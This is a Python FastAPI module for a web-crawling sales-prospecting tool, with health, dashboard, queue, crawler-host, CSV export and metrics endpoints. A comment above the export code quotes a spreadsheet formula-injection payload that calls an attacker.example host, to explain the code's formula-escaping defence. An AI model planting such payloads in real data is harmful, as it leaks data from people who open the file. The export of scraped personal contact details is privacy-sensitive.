"""Health, metrics, dashboard and operational-control endpoints."""

from __future__ import annotations

import csv
import io
import uuid
from datetime import datetime, timezone
from typing import Any

from fastapi import APIRouter, Depends, HTTPException, Query
from fastapi.responses import PlainTextResponse, StreamingResponse
from sqlalchemy import func, select, text, update
from sqlalchemy.orm import Session

from app.api.deps import require_token
from app.api.schemas import (
    DashboardStats,
    HostHealthOut,
    JobListResponse,
    JobOut,
    QueueStat,
    SourceOut,
)
from app.config import get_settings
from app.core.blockers import BLOCKERS, classify_buyers, open_reviews, tally
from app.core.evidence import source_scoreboard
from app.core.evidence_store import store_stats
from app.core.outreach import imported_ids
from app.core.resolution import open_merge_reviews
from app.db import get_db
from app.jobq import enqueue, queue_stats
from app.logging_setup import get_logger
from app.models.base import (
    BuyerTier,
    DomainStatus,
    EmailStatus,
    JobStatus,
    OrgStatus,
    ProspectStatus,
)
from app.models.evidence import Evidence, RawDocument, Source
from app.models.ops import HostHealth, Job
from app.models.organization import Domain, Organization
from app.models.person import Email, Person
from app.sources import is_runnable

log = get_logger(__name__)

health_router = APIRouter(prefix="/health", tags=["health"])
router = APIRouter(prefix="/api", tags=["system"], dependencies=[Depends(require_token)])


# --- Health: deliberately unauthenticated ---------------------------------
# Container orchestrators cannot present a bearer token, and these endpoints
# expose no data — only whether the process is alive and whether it can reach
# its database.


@health_router.get("/live")
def liveness() -> dict[str, str]:
    return {"status": "ok"}


@health_router.get("/ready")
def readiness(db: Session = Depends(get_db)) -> dict[str, Any]:
    try:
        db.execute(text("SELECT 1"))
    except Exception as exc:  # noqa: BLE001
        raise HTTPException(503, f"database unavailable: {type(exc).__name__}") from exc
    return {"status": "ready", "database": "ok"}


# --- Dashboard ------------------------------------------------------------


@router.get("/stats", response_model=DashboardStats)
def dashboard_stats(db: Session = Depends(get_db)) -> DashboardStats:
    def count_orgs(status: OrgStatus) -> int:
        return db.execute(
            select(func.count(Organization.id)).where(Organization.status == status)
        ).scalar_one()

    documents = store_stats(db)
    now = datetime.now(timezone.utc)

    from app.models.base import ProspectStatus
    from app.models.prospect import Prospect

    def count_prospects(status: ProspectStatus | None = None) -> int:
        stmt = select(func.count(Prospect.id))
        if status is not None:
            stmt = stmt.where(Prospect.status == status)
        return db.execute(stmt).scalar_one()

    buyers = db.execute(
        select(func.count(Person.id)).where(Person.buyer_tier != BuyerTier.NON_BUYER)
    ).scalar_one()

    # Two different things, deliberately counted separately. A candidate is any
    # contact detail we hold at all; a usable contact is one strong enough to
    # act on. Reporting only the first would make the funnel look far healthier
    # than it is, which is the exact overclaim this product exists to avoid.
    #
    # A booking page counts in both, or the "usable" subset could exceed the
    # whole it is a subset of — which is what the dashboard showed.
    booking_only = db.execute(
        select(func.count(Person.id)).where(
            Person.buyer_tier != BuyerTier.NON_BUYER,
            Person.booking_url.is_not(None),
            Person.id.not_in(select(Email.person_id).where(Email.person_id.is_not(None))),
        )
    ).scalar_one()
    contact_candidates = db.execute(
        select(func.count(func.distinct(Email.person_id))).where(
            Email.person_id.is_not(None)
        )
    ).scalar_one() + booking_only
    usable_contacts = db.execute(
        select(func.count(func.distinct(Email.person_id))).where(
            Email.person_id.is_not(None),
            Email.status.in_([EmailStatus.DELIVERABLE, EmailStatus.ACCEPT_ALL]),
        )
    ).scalar_one()
    usable_contacts += booking_only
    accepted = count_prospects(ProspectStatus.ACCEPTED)

    return DashboardStats(
        contact_candidates=contact_candidates,
        usable_contacts=usable_contacts,
        buyer_to_contact_pct=round(100 * usable_contacts / buyers, 1) if buyers else 0.0,
        buyer_to_accepted_pct=round(100 * accepted / buyers, 1) if buyers else 0.0,
        prospects_total=count_prospects(),
        prospects_accepted=accepted,
        prospects_missing_contact=count_prospects(ProspectStatus.MISSING_CONTACT),
        prospects_insufficient_evidence=count_prospects(
            ProspectStatus.INSUFFICIENT_EVIDENCE
        ),
        prospects_rejected=count_prospects(ProspectStatus.REJECTED),
        organizations_total=db.execute(
            select(func.count(Organization.id)).where(
                Organization.status != OrgStatus.MERGED
            )
        ).scalar_one(),
        organizations_qualified=count_orgs(OrgStatus.QUALIFIED),
        organizations_active=count_orgs(OrgStatus.ACTIVE),
        organizations_rejected=count_orgs(OrgStatus.REJECTED),
        organizations_discovered=count_orgs(OrgStatus.DISCOVERED),
        organizations_imported=db.execute(
            select(func.count(Organization.id)).where(
                Organization.id.in_(imported_ids()), Organization.status != OrgStatus.MERGED
            )
        ).scalar_one(),
        organizations_imported_waiting=db.execute(
            select(func.count(Organization.id)).where(
                Organization.id.in_(imported_ids()),
                Organization.status == OrgStatus.DISCOVERED,
            )
        ).scalar_one(),
        domains_verified=db.execute(
            select(func.count(Domain.id)).where(Domain.status == DomainStatus.VERIFIED)
        ).scalar_one(),
        buyers_total=buyers,
        emails_deliverable=db.execute(
            select(func.count(Email.id)).where(Email.status == EmailStatus.DELIVERABLE)
        ).scalar_one(),
        evidence_rows=db.execute(select(func.count(Evidence.id))).scalar_one(),
        raw_documents=documents["documents"],
        raw_bytes=documents["raw_bytes"],
        deduplicated_fetches=documents["deduplicated_fetches"],
        merge_reviews_pending=db.execute(
            select(func.count()).select_from(open_merge_reviews().subquery())
        ).scalar_one(),
        hosts_in_cooldown=db.execute(
            select(func.count(HostHealth.id)).where(HostHealth.cooldown_until > now)
        ).scalar_one(),
        hosts_banned=db.execute(
            select(func.count(HostHealth.id)).where(HostHealth.is_banned.is_(True))
        ).scalar_one(),
        queue=[QueueStat(**s) for s in queue_stats(db)],
    )


# --- Sources --------------------------------------------------------------


@router.get("/coverage")
def field_coverage(
    db: Session = Depends(get_db), _: None = Depends(require_token)
) -> dict:
    """Per-field coverage across the buyer corpus.

    Deliberately not reduced to a single "has contact" number: completeness,
    contactability and confidence are three different questions and the whole
    point of this endpoint is that they are reported separately.
    """
    from app.core.coverage import compute_coverage

    return compute_coverage(db).as_dict()


@router.get("/sources", response_model=list[SourceOut])
def list_sources(db: Session = Depends(get_db)) -> list[SourceOut]:
    """Measured per-source performance (spec §14), not configured intent."""
    return [SourceOut(**row) for row in source_scoreboard(db)]


@router.post("/sources/{source_key}/run")
def run_source(source_key: str, db: Session = Depends(get_db)) -> dict[str, Any]:
    """Queue a discovery run. Returns 409 if one is already outstanding."""
    source = db.execute(
        select(Source).where(Source.key == source_key)
    ).scalar_one_or_none()
    if source is None:
        raise HTTPException(404, "source not found")
    if not source.enabled:
        raise HTTPException(409, "source is disabled")
    if not is_runnable(source.adapter):
        # `company_site` labels evidence read off company websites; it has no
        # discovery adapter. Queueing it produced a job that could only die.
        raise HTTPException(
            409, "this source labels evidence and cannot be run on its own"
        )

    job_id = enqueue(
        db,
        "source.discover",
        {"source_id": str(source.id)},
        priority=80.0,
        dedup_key=f"source.discover:{source.id}",
    )
    db.commit()

    if job_id is None:
        raise HTTPException(409, "a discovery run for this source is already queued")
    return {"job_id": str(job_id), "source": source_key, "status": "queued"}


@router.post("/sources/{source_key}/enabled")
def set_source_enabled(
    source_key: str, enabled: bool = Query(...), db: Session = Depends(get_db)
) -> dict[str, Any]:
    source = db.execute(
        select(Source).where(Source.key == source_key)
    ).scalar_one_or_none()
    if source is None:
        raise HTTPException(404, "source not found")
    source.enabled = enabled
    db.commit()
    log.info("source.enabled_changed", source=source_key, enabled=enabled)
    return {"source": source_key, "enabled": enabled}


# --- Crawl health ---------------------------------------------------------


@router.get("/hosts", response_model=list[HostHealthOut])
def list_hosts(
    db: Session = Depends(get_db),
    limit: int = Query(100, ge=1, le=500),
    problems_only: bool = Query(False),
) -> list[HostHealthOut]:
    """Per-host crawl state — the operator's view of IP-safety."""
    stmt = select(HostHealth)
    if problems_only:
        now = datetime.now(timezone.utc)
        stmt = stmt.where(
            (HostHealth.is_banned.is_(True))
            | (HostHealth.cooldown_until > now)
            | (HostHealth.consecutive_failures > 0)
        )
    stmt = stmt.order_by(
        HostHealth.is_banned.desc(),
        HostHealth.total_blocks.desc(),
        HostHealth.total_requests.desc(),
    ).limit(limit)
    return list(db.execute(stmt).scalars().all())


@router.post("/hosts/{hostname}/unban")
def unban_host(hostname: str, db: Session = Depends(get_db)) -> dict[str, Any]:
    """Clear a ban after the operator has decided it is safe to resume."""
    host = db.execute(
        select(HostHealth).where(HostHealth.hostname == hostname)
    ).scalar_one_or_none()
    if host is None:
        raise HTTPException(404, "host not found")

    host.is_banned = False
    host.ban_reason = None
    host.cooldown_until = None
    host.consecutive_blocks = 0
    host.consecutive_failures = 0
    db.commit()
    log.warning("host.unbanned", hostname=hostname)
    return {"hostname": hostname, "is_banned": False}


# --- Queue ----------------------------------------------------------------


@router.get("/queue", response_model=list[QueueStat])
def get_queue(db: Session = Depends(get_db)) -> list[QueueStat]:
    return [QueueStat(**s) for s in queue_stats(db)]


@router.get("/jobs", response_model=JobListResponse)
def list_jobs(
    db: Session = Depends(get_db),
    status: JobStatus = Query(JobStatus.DEAD),
    limit: int = Query(100, ge=1, le=500),
) -> JobListResponse:
    """Individual jobs, newest first. Defaults to the ones that gave up."""
    counts = {s.value: 0 for s in JobStatus}
    counts.update(
        {str(k): v for k, v in
         db.execute(select(Job.status, func.count(Job.id)).group_by(Job.status)).all()}
    )
    jobs = db.execute(
        select(Job).where(Job.status == status)
        .order_by(func.coalesce(Job.finished_at, Job.created_at).desc(), Job.id)
        .limit(limit)
    ).scalars().all()

    def ids(key: str) -> set[uuid.UUID]:
        found = set()
        for job in jobs:
            try:
                found.add(uuid.UUID(str((job.payload or {}).get(key))))
            except ValueError:
                continue
        return found

    names: dict[str, str] = {}
    for key, column, name in (
        ("organization_id", Organization.id, Organization.canonical_name),
        ("person_id", Person.id, Person.full_name),
        ("source_id", Source.id, Source.name),
    ):
        wanted = ids(key)
        if wanted:
            names.update(
                {str(i): n for i, n in
                 db.execute(select(column, name).where(column.in_(wanted))).all()}
            )

    items = []
    for job in jobs:
        out = JobOut.model_validate(job)
        payload = job.payload or {}
        out.subject = next(
            (names[str(payload[k])] for k in ("person_id", "organization_id", "source_id")
             if str(payload.get(k)) in names), None,
        )
        items.append(out)
    return JobListResponse(total=counts[status.value], counts=counts, items=items)


def _dead_job(db: Session, job_id: uuid.UUID) -> Job:
    job = db.execute(select(Job).where(Job.id == job_id).with_for_update()).scalar_one_or_none()
    if job is None:
        raise HTTPException(404, "job not found")
    if job.status != JobStatus.DEAD:
        raise HTTPException(409, f"only a stopped job can be changed; this one is {job.status}")
    return job


@router.post("/jobs/{job_id}/retry")
def retry_job(job_id: uuid.UUID, db: Session = Depends(get_db)) -> dict[str, Any]:
    """Queue a stopped job again, as new work with a fresh set of attempts."""
    job = _dead_job(db, job_id)
    new_id = enqueue(
        db, job.job_type, job.payload, priority=job.priority,
        dedup_key=job.dedup_key, max_attempts=job.max_attempts, target_host=job.target_host,
    )
    job.status = JobStatus.CANCELLED
    db.commit()
    return {"job_id": str(new_id), "status": "queued"}


@router.post("/jobs/dismiss-stopped")
def dismiss_stopped_jobs(db: Session = Depends(get_db)) -> dict[str, Any]:
    """Acknowledge every stopped job. They stay on record as cancelled."""
    result = db.execute(
        update(Job).where(Job.status == JobStatus.DEAD.value)
        .values(status=JobStatus.CANCELLED.value)
    )
    db.commit()
    return {"dismissed": result.rowcount}


@router.post("/jobs/{job_id}/dismiss")
def dismiss_job(job_id: uuid.UUID, db: Session = Depends(get_db)) -> dict[str, Any]:
    job = _dead_job(db, job_id)
    job.status = JobStatus.CANCELLED
    db.commit()
    return {"job_id": str(job_id), "status": "cancelled"}


# --- Export ---------------------------------------------------------------

# Characters that make a spreadsheet treat a cell as a formula rather than
# text. Every string in this export was parsed off a page the crawler visited,
# so a job title of `=WEBSERVICE("https://attacker.example/?"&B2)` is entirely
# within an attacker's control — and it executes in the operator's desktop
# spreadsheet, not in this application.
_FORMULA_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def _csv_safe(value: Any) -> Any:
    """Neutralise a cell so a spreadsheet reads it as text.

    Prefixing with an apostrophe is the standard mitigation: Excel and
    LibreOffice both treat the result as a literal string and hide the
    apostrophe, so the exported value still reads correctly to a human.
    """
    if not isinstance(value, str) or not value:
        return value
    if value.startswith(_FORMULA_PREFIXES):
        return "'" + value
    return value


EXPORT_COLUMNS = [
    # Person first: the export's unit is a prospect, not a company.
    # contactability sits beside status because they answer different
    # questions, and a downstream process that needs an email must be able to
    # filter on the difference rather than infer it.
    "prospect_id", "status", "contactability", "confidence",
    "full_name", "title", "buyer_tier", "function", "buyer_relevance",
    "email", "email_status", "email_acquisition",
    # Person contact points and company contact points, never interleaved.
    "person_phone", "booking_url", "linkedin_url",
    "personal_site", "professional_url",
    "company", "domain", "country", "industry", "size_band", "employee_count",
    "city", "icp_score", "company_email", "company_phone", "company_address",
    "organization_confidence", "identity_confidence", "role_confidence",
    "contact_confidence", "blocked_on",
    "source", "evidence_count", "first_accepted_at", "last_evaluated_at",
    "evidence_url",
]


@router.get("/export/prospects.csv")
def export_prospects(
    db: Session = Depends(get_db),
    limit: int = Query(10_000, ge=1, le=100_000),
    status: str = Query("accepted", description="prospect statuses, or 'all'"),
    min_confidence: float = Query(0.0, ge=0, le=1),
    q: str | None = Query(None, max_length=200),
    buyer_tier: list[str] | None = Query(None),
    missing: list[str] | None = Query(None),
    country: list[str] | None = Query(None),
    contactability: list[str] | None = Query(None),
    email_status: list[str] | None = Query(None),
    stale: bool | None = Query(None),
    blocker: str | None = Query(None),
    review: str | None = Query(None),
) -> StreamingResponse:
    """Export prospects as CSV — one row per person.

    Defaults to `accepted` only, because that is what the product is for. Other
    statuses are exportable on request so an operator can work the gaps:
    `missing_contact` is a list of the right people who need an address,
    `insufficient_evidence` is a list of records that need corroboration.

    Every row carries `blocked_on` and the four confidence axes, so a rejected
    or incomplete row explains itself rather than arriving as a mystery, and
    `evidence_url` links back to the provenance (spec §46).

    Suppressed prospects are excluded here rather than at ingest, so a
    suppression added later still takes effect on export.
    """
    from sqlalchemy.orm import Session as SASession

    from app.api.prospects import _apply_filters as _filter_people
    from app.models.prospect import Prospect

    # Validated here, not inside the generator. Once StreamingResponse has
    # begun, the 200 and the Content-Disposition are already on the wire, so a
    # failure downstream arrives as a *truncated CSV that opens cleanly* —
    # measured: `?status=acepted` returned 200 with the header row and nothing
    # else. A half-written export is worse than an error, because nothing
    # downstream can tell it apart from a small one.
    valid = {s.value for s in ProspectStatus}
    statuses = (
        sorted(valid) if status.strip() == "all"
        else [s.strip() for s in status.split(",") if s.strip()]
    )
    unknown = [s for s in statuses if s not in valid]
    if blocker is not None and blocker not in BLOCKERS:
        raise HTTPException(422, f"unknown blocker; expected any of {list(BLOCKERS)}")
    if review not in (None, "active", "undecided", "keep", "research", "not_fit"):
        raise HTTPException(422, "unknown review filter")
    if unknown:
        raise HTTPException(
            status_code=422,
            detail=f"unknown status {unknown}; expected any of {sorted(valid)}",
        )
    if not statuses:
        raise HTTPException(status_code=422, detail="status must not be empty")

    # The response streams *after* FastAPI has unwound the dependency stack, so
    # the request-scoped session is already closed by the time the generator
    # runs. Touching it there silently checks a connection back out of the pool
    # that nothing returns until garbage collection, and a few concurrent
    # exports exhaust the pool. The generator therefore owns its own
    # short-lived sessions, bound to the same engine — taking the bind rather
    # than a global factory keeps the test override working.
    bind = db.get_bind()

    #: Rows per round trip. Small enough that memory is bounded, large enough
    #: that a 100k export is not 100k queries.
    CHUNK = 500

    # Membership is fixed in one short transaction, then the rows are fetched
    # by id. OFFSET paging across independent transactions is not a snapshot:
    # each chunk gets its own READ COMMITTED view while workers rewrite the
    # confidence the ordering is built on, so a row whose score rises shifts
    # every later row up one and the row at that boundary is never emitted,
    # while a row whose score falls is emitted twice. A list of ids is a real
    # membership snapshot and costs ~16 bytes each — 1.6 MB at the 100k cap.
    with SASession(bind=bind) as ids_session:
        # The same filters the People screen applies, so "export this list" means
        # the list on the screen.
        chosen = _filter_people(
            select(Prospect.id), q=q, status=None, country=country,
            buyer_tier=buyer_tier, function=None, email_status=email_status, acquisition=None,
            size_band=None, source=None, min_confidence=None, min_icp=None,
            has_email=None, missing=missing, contactability=contactability, stale=stale,
            # Someone ruled out appears only when asked for by name.
            review=review or "active",
        )
        if blocker is not None:
            chosen = chosen.where(Prospect.person_id.in_(
                [i for i, b in classify_buyers(ids_session).items() if b.group == blocker]
            ))
        ordered_ids = list(
            ids_session.execute(
                chosen
                .where(
                    Prospect.status.in_(statuses),
                    Prospect.status != ProspectStatus.SUPPRESSED,
                    Prospect.confidence >= min_confidence,
                )
                # id is the final tiebreaker so the order is total: without it,
                # rows sharing a confidence and a name have no defined order.
                .order_by(
                    Prospect.confidence.desc(), Prospect.full_name, Prospect.id
                )
                .limit(limit)
            ).scalars()
        )

    def _page(session: SASession, offset: int) -> list[Prospect]:
        window = ordered_ids[offset : offset + CHUNK]
        if not window:
            return []
        rows = {
            row.id: row
            for row in session.execute(
                select(Prospect).where(Prospect.id.in_(window))
            ).scalars()
        }
        # Preserve the snapshot's order, and skip anything deleted since.
        return [rows[i] for i in window if i in rows]

    organization_cache: dict[Any, Organization] = {}
    person_cache: dict[Any, Person] = {}

    def stream():
        buffer = io.StringIO()
        writer = csv.writer(buffer)
        writer.writerow(EXPORT_COLUMNS)
        yield buffer.getvalue()
        buffer.seek(0)
        buffer.truncate(0)

        offset = 0
        while offset < len(ordered_ids):
            session = SASession(bind=bind)
            try:
                rows = _page(session, offset)
                if not rows:
                    offset += CHUNK
                    continue
                for prospect in rows:
                    organization = organization_cache.get(prospect.organization_id)
                    if organization is None:
                        organization = session.get(Organization, prospect.organization_id)
                        organization_cache[prospect.organization_id] = organization
                    person = person_cache.get(prospect.person_id)
                    if person is None:
                        person = session.get(Person, prospect.person_id)
                        person_cache[prospect.person_id] = person

                    reasons = prospect.acceptance_reasons or {}
                    blocked = ", ".join(reasons.get("blocking_failures", []))

                    writer.writerow(
                        [
                            _csv_safe(v)
                            for v in [
                            str(prospect.id), str(prospect.status),
                            str(prospect.contactability), round(prospect.confidence, 3),
                            prospect.full_name, prospect.title or "",
                            str(prospect.buyer_tier), prospect.function or "",
                            round(prospect.buyer_relevance, 3),
                            prospect.email_address or "", prospect.email_status or "",
                            prospect.email_acquisition or "",
                            prospect.phone or "",
                            prospect.booking_url or "",
                            (person.linkedin_url if person else "") or "",
                            prospect.personal_site or "",
                            prospect.professional_url or "",
                            prospect.company_name, prospect.domain or "",
                            prospect.country_code or "",
                            (organization.industry if organization else "") or "",
                            prospect.size_band or "",
                            (organization.employee_count if organization else "") or "",
                            prospect.city or "",
                            prospect.icp_score or "",
                            (organization.contact_email if organization else "") or "",
                            prospect.company_phone or "",
                            ((organization.headquarters_address if organization else "") or "").replace("\n", " "),
                            round(prospect.organization_confidence, 3),
                            round(prospect.identity_confidence, 3),
                            round(prospect.role_confidence, 3),
                            round(prospect.contact_confidence, 3),
                            blocked,
                            prospect.origin_source_key or "",
                            prospect.evidence_count,
                            prospect.first_accepted_at or "",
                            prospect.last_evaluated_at or "",
                            f"/api/prospects/{prospect.id}",
                            ]
                        ]
                    )
                    yield buffer.getvalue()
                    buffer.seek(0)
                    buffer.truncate(0)

                offset += CHUNK
            finally:
                # Closed on every path, including the client hanging up
                # mid-stream: an abandoned download must not strand a
                # connection in the pool.
                session.close()


    stamp = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M")
    return StreamingResponse(
        stream(),
        media_type="text/csv",
        headers={"Content-Disposition": f'attachment; filename="prospects-{stamp}.csv"'},
    )


COMPANY_EXPORT_COLUMNS = [
    "company_id", "company", "website", "country", "industry", "employee_count",
    "status", "score", "rejected_because", "company_email", "company_phone",
    "company_address", "buyers", "buyers_ready", "buyers_more_work",
    "buyers_nothing_published", "buyers_no_email", "first_seen_at", "next_check_at",
]


@router.get("/export/companies.csv")
def export_companies(
    db: Session = Depends(get_db),
    status: str = Query("qualified,active", description="company statuses, or 'all'"),
    q: str | None = Query(None, max_length=200),
    imported: bool | None = Query(None),
) -> StreamingResponse:
    """Export companies as CSV — one row per company, merged records excluded."""
    from app.api.organizations import _apply_filters, _live, rejection_reason

    valid = {s.value for s in OrgStatus} - {OrgStatus.MERGED.value}
    if status.strip() == "all":
        statuses: list[str] | None = None
    else:
        statuses = [s.strip() for s in status.split(",") if s.strip()]
        unknown = [s for s in statuses if s not in valid]
        if unknown or not statuses:
            raise HTTPException(
                422, f"unknown status {unknown}; expected any of {sorted(valid)} or 'all'"
            )

    reviews = open_reviews(db)
    groups: dict[uuid.UUID, list[str]] = {}
    for person_id, blocker in classify_buyers(db).items():
        review = reviews.get(person_id)
        if review is None or str(review.decision) != "not_fit":
            groups.setdefault(blocker.organization_id, []).append(blocker.group)

    organizations = db.execute(
        _apply_filters(
            _live(select(Organization)), q=q, status=statuses, country=None,
            min_icp=None, max_icp=None, has_domain=None, has_buyers=None,
            imported=imported,
        ).order_by(Organization.icp_score.desc().nullslast(), Organization.canonical_name,
                   Organization.id)
    ).scalars().all()

    # Built whole while the request session is open: a company row is small and
    # there are far fewer companies than people.
    buffer = io.StringIO()
    writer = csv.writer(buffer)
    writer.writerow(COMPANY_EXPORT_COLUMNS)
    for org in organizations:
        counts = tally(groups.get(org.id, []))
        writer.writerow([
            _csv_safe(v) for v in [
                str(org.id), org.canonical_name, org.primary_domain or "",
                org.country_code or "", org.industry or "",
                "" if org.employee_count is None else org.employee_count,
                str(org.status), "" if org.icp_score is None else org.icp_score,
                rejection_reason(org) or "", org.contact_email or "", org.phone or "",
                (org.headquarters_address or "").replace("\n", " "),
                sum(counts.values()), counts["ready"], counts["more_work"],
                counts["nothing_published"], counts["no_email"],
                org.first_seen_at or "", org.refresh_due_at or "",
            ]
        ])

    stamp = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M")
    return StreamingResponse(
        iter([buffer.getvalue()]), media_type="text/csv",
        headers={"Content-Disposition": f'attachment; filename="companies-{stamp}.csv"'},
    )


def _tier(score: float | None) -> str:
    if score is None:
        return ""
    return "a" if score >= 75 else "b" if score >= 50 else "c" if score >= 30 else "d"


# --- Prometheus -----------------------------------------------------------


@router.get("/metrics", response_class=PlainTextResponse)
def metrics(db: Session = Depends(get_db)) -> str:
    """Prometheus exposition.

    Generated on demand from the database rather than kept in process memory:
    the API runs as several workers, and per-process counters would each report
    a different fraction of the truth.
    """
    lines: list[str] = []

    def gauge(name: str, value: float, help_text: str, labels: str = "") -> None:
        if not any(line.startswith(f"# TYPE {name} ") for line in lines):
            lines.append(f"# HELP {name} {help_text}")
            lines.append(f"# TYPE {name} gauge")
        lines.append(f"{name}{labels} {value}")

    for status_value in OrgStatus:
        count = db.execute(
            select(func.count(Organization.id)).where(Organization.status == status_value)
        ).scalar_one()
        gauge(
            "pra_organizations", count, "Organizations by lifecycle status",
            f'{{status="{status_value.value}"}}',
        )

    for stat in queue_stats(db):
        for state in ("pending", "running", "dead"):
            gauge(
                "pra_queue_jobs", stat[state], "Queued jobs by type and state",
                f'{{job_type="{stat["job_type"]}",state="{state}"}}',
            )
        if stat["oldest_pending_age_seconds"] is not None:
            gauge(
                "pra_queue_oldest_pending_seconds",
                stat["oldest_pending_age_seconds"],
                "Age of the oldest pending job",
                f'{{job_type="{stat["job_type"]}"}}',
            )

    from app.models.prospect import Prospect as _Prospect

    for status_value in ProspectStatus:
        count = db.execute(
            select(func.count(_Prospect.id)).where(_Prospect.status == status_value)
        ).scalar_one()
        gauge(
            "pra_prospects", count, "Prospects by acceptance status",
            f'{{status="{status_value.value}"}}',
        )

    gauge(
        "pra_hosts_banned",
        db.execute(
            select(func.count(HostHealth.id)).where(HostHealth.is_banned.is_(True))
        ).scalar_one(),
        "Hosts banned after repeated blocking",
    )
    gauge(
        "pra_evidence_rows",
        db.execute(select(func.count(Evidence.id))).scalar_one(),
        "Total evidence observations",
    )
    documents = store_stats(db)
    gauge("pra_raw_documents", documents["documents"], "Stored raw documents")
    gauge("pra_raw_bytes", documents["raw_bytes"], "Bytes of stored raw evidence")

    return "\n".join(lines) + "\n"
